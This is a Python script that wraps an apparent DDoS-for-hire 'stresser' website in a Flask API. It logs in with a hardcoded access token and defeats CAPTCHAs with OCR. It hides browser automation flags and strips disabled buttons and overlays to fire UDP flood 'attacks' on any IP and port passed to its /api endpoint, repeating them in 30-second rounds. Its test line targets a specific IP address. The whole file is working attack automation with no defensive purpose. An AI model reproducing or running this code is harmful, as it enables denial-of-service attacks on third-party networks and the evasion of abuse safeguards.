from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
import logging
import requests
from datetime import datetime
import io
import base64
import os
import subprocess

# ==================== CONFIGURATION - FILL THESE ====================

# TODO: FILL YOUR WEBSITE URL HERE
WEBSITE_URL = "https://satellitestress.st"  # <-- CHANGE THIS

# TODO: FILL YOUR ACCESS TOKEN HERE (from register page)
ACCESS_TOKEN = "fac30a434863983ef2da6251fad4638093580859b7ec3844fc9a03c2690a06a7"  # <-- CHANGE THIS

# ==================== END CONFIGURATION ====================

logging.basicConfig(
    filename='api.log',
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

app = Flask(__name__)
task_queue = queue.Queue()

driver = None
wait = None

def setup_browser():
    """Setup Chrome browser"""
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    chrome_options.add_argument("--disable-logging")
    chrome_options.add_argument("--log-level=3")
    
    try:
        service = Service(ChromeDriverManager().install())
        driver = webdriver.Chrome(service=service, options=chrome_options)
        return driver
    except Exception as e:
        print(f"[-] Browser error: {e}")
        return None

def solve_captcha_with_ocr(captcha_element):
    """Solve CAPTCHA using OCR"""
    try:
        # Take screenshot of CAPTCHA element
        captcha_element.screenshot("/tmp/captcha.png")
        
        # Use tesseract to read text
        result = subprocess.run(
            ['tesseract', '/tmp/captcha.png', 'stdout', '--psm', '8', '-c', 'tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'],
            capture_output=True, text=True
        )
        
        captcha_text = result.stdout.strip().upper()
        captcha_text = ''.join(c for c in captcha_text if c.isalnum())
        
        if captcha_text:
            print(f"[+] OCR solved CAPTCHA: {captcha_text}")
            return captcha_text
        return None
    except Exception as e:
        print(f"[-] OCR error: {e}")
        return None

def find_and_solve_captcha():
    """Find CAPTCHA on current page and solve it automatically"""
    try:
        # Wait a bit for CAPTCHA to load
        time.sleep(2)
        
        # Find CAPTCHA image
        captcha_selectors = [
            "//img[contains(@src, 'captcha')]",
            "//img[contains(@src, 'Captcha')]",
            "//img[contains(@alt, 'captcha')]",
            "//div[contains(@class, 'captcha')]//img",
            "//img[contains(@id, 'captcha')]",
            "//*[contains(@class, 'captcha-img')]",
            "//img[contains(@src, 'verification')]"
        ]
        
        for selector in captcha_selectors:
            try:
                captcha_img = driver.find_element(By.XPATH, selector)
                print(f"[+] Found CAPTCHA image")
                
                # Solve with OCR
                captcha_text = solve_captcha_with_ocr(captcha_img)
                
                if captcha_text:
                    # Find CAPTCHA input field
                    input_selectors = [
                        "//input[@name='captcha']",
                        "//input[@id='captcha']",
                        "//input[@placeholder*='captcha']",
                        "//input[@placeholder*='Captcha']",
                        "//input[contains(@class, 'captcha')]",
                        "//input[contains(@name, 'captcha')]"
                    ]
                    
                    for input_selector in input_selectors:
                        try:
                            captcha_input = driver.find_element(By.XPATH, input_selector)
                            captcha_input.clear()
                            captcha_input.send_keys(captcha_text)
                            print(f"[+] CAPTCHA auto-filled: {captcha_text}")
                            time.sleep(1)
                            return True
                        except:
                            continue
                else:
                    print("[!] OCR failed, waiting for manual input...")
                    input("Press ENTER after manually solving CAPTCHA...")
                    return True
                    
            except:
                continue
        
        print("[!] No CAPTCHA found on page")
        return True
        
    except Exception as e:
        print(f"[-] CAPTCHA error: {e}")
        return True

def init_session():
    """Login with automatic CAPTCHA solving"""
    global driver, wait
    print("[*] Logging into SatelliteStress...")
    
    driver = setup_browser()
    if not driver:
        return False
    
    wait = WebDriverWait(driver, 30)
    
    try:
        # Go to login page
        driver.get(f"{WEBSITE_URL}/auth")
        time.sleep(5)
        print(f"[+] Loaded: {WEBSITE_URL}/auth")
        
        # Auto-solve CAPTCHA if present
        find_and_solve_captcha()
        
        # Enter access token
        token_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        token_input.clear()
        token_input.send_keys(ACCESS_TOKEN)
        print("[+] Access token entered")
        time.sleep(2)
        
        # Click login
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        # Check for CAPTCHA after login
        time.sleep(3)
        find_and_solve_captcha()
        
        # Wait for redirect
        time.sleep(8)
        
        # Go to dashboard
        driver.get(f"{WEBSITE_URL}/dashboard")
        time.sleep(5)
        print("[+] Dashboard loaded")
        
        return True
        
    except Exception as e:
        print(f"[-] Login error: {e}")
        return False

def clear_field(element):
    """Clear input field"""
    try:
        element.click()
        element.send_keys(Keys.CONTROL + "a")
        element.send_keys(Keys.BACKSPACE)
        time.sleep(0.2)
    except:
        try:
            element.clear()
        except:
            pass

def launch_attack(target_ip, target_port, duration):
    """Launch attack with automatic CAPTCHA handling on attack panel"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        # Go to attack hub
        driver.get(f"{WEBSITE_URL}/attack-hub")
        time.sleep(5)
        print("[+] Attack hub loaded")
        
        # ========== AUTO CAPTCHA ON ATTACK PANEL ==========
        print("[*] Checking for CAPTCHA on attack panel...")
        find_and_solve_captcha()
        # ==================================================
        
        # Remove overlays
        driver.execute_script("""
            var overlays = document.querySelectorAll('.mud-overlay');
            overlays.forEach(el => el.remove());
        """)
        time.sleep(0.5)
        
        # Find IP input
        ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
        clear_field(ip_input)
        ip_input.send_keys(target_ip)
        print(f"[+] IP set: {target_ip}")
        time.sleep(0.5)
        
        # Find all number inputs
        number_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        
        # Set port
        if len(number_inputs) > 0:
            clear_field(number_inputs[0])
            number_inputs[0].send_keys(str(target_port))
            print(f"[+] Port set: {target_port}")
        time.sleep(0.5)
        
        # Select UDP-FREE method
        try:
            method_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'UDP-FREE')]")
            for btn in method_btns:
                if "UDP-FREE" in btn.text or "UDP" in btn.text:
                    driver.execute_script("arguments[0].click();", btn)
                    print("[+] Method: UDP-FREE selected")
                    break
        except:
            print("[!] Method selector not found, continuing...")
        time.sleep(0.5)
        
        # Set duration
        if len(number_inputs) > 1:
            clear_field(number_inputs[1])
            number_inputs[1].send_keys(str(duration))
            print(f"[+] Duration set: {duration}s")
        time.sleep(0.5)
        
        # ========== CHECK CAPTCHA AGAIN BEFORE LAUNCH ==========
        print("[*] Final CAPTCHA check before launch...")
        find_and_solve_captcha()
        # =======================================================
        
        # Click launch button
        launch_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        driver.execute_script("arguments[0].removeAttribute('disabled');", launch_btn)
        time.sleep(0.5)
        driver.execute_script("arguments[0].click();", launch_btn)
        
        print(f"[✓] Attack launched: {target_ip}:{target_port}")
        logging.info(f"Attack launched: {target_ip}:{target_port}")
        return True
        
    except Exception as e:
        print(f"[-] Attack error: {e}")
        logging.error(f"Attack error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            # Each attack round is 30 seconds max
            attack_duration = 30
            rounds = total_time // attack_duration
            remainder = total_time % attack_duration
            
            for round_num in range(rounds):
                if round_num > 0:
                    print(f"[*] Waiting 30 seconds before next round...")
                    time.sleep(30)
                
                print(f"[*] Round {round_num + 1}/{rounds}")
                success = launch_attack(target_ip, target_port, attack_duration)
                
                if not success:
                    print(f"[-] Round {round_num + 1} failed!")
                    # Try to refresh session
                    driver.refresh()
                    time.sleep(3)
                    find_and_solve_captcha()
            
            if remainder > 0:
                if rounds > 0:
                    time.sleep(30)
                print(f"[*] Final round: {remainder}s")
                launch_attack(target_ip, target_port, remainder)
            
            print(f"[✓] Attack completed for {target_ip}:{target_port}!")
            logging.info(f"Attack completed: {target_ip}:{target_port}")
            
        except Exception as e:
            print(f"[-] Worker error: {e}")
            logging.error(f"Worker error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    """Main API endpoint"""
    ip = request.args.get('ip')
    port = request.args.get('port')
    time_param = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not time_param:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    try:
        port = int(port)
        duration = int(time_param)
    except ValueError:
        return jsonify({"status": "error", "message": "Port and Time must be numbers"}), 400
    
    if duration < 10:
        return jsonify({"status": "error", "message": "Minimum time is 10 seconds"}), 400
    if duration > 400:
        return jsonify({"status": "error", "message": "Maximum time is 400 seconds"}), 400
    if port < 1 or port > 65535:
        return jsonify({"status": "error", "message": "Invalid port"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    logging.info(f"API call: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize(),
        "website": WEBSITE_URL
    })

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API SERVER")
    print("WITH AUTO CAPTCHA ON LOGIN & ATTACK PANEL")
    print("="*60)
    print(f"Website: {WEBSITE_URL}")
    print(f"Token: {ACCESS_TOKEN[:20]}...")
    print("="*60)
    
    # Install tesseract if not present
    try:
        subprocess.run(['tesseract', '--version'], capture_output=True)
        print("[+] Tesseract OCR installed")
    except:
        print("[!] Tesseract not found. Installing...")
        subprocess.run(['sudo', 'apt', 'update'], capture_output=True)
        subprocess.run(['sudo', 'apt', 'install', '-y', 'tesseract-ocr'], capture_output=True)
        print("[+] Tesseract installed")
    
    if not init_session():
        print("[-] Login failed! Check your credentials.")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 Test:")
    print("   curl 'http://localhost:5005/api?ip=104.29.138.132&port=80&time=60'")
    print("\n🤖 AUTO CAPTCHA FEATURES:")
    print("   ✅ Login page CAPTCHA - Auto solved")
    print("   ✅ Attack panel CAPTCHA - Auto solved")
    print("   ✅ Pre-launch CAPTCHA - Auto solved")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5005, debug=False)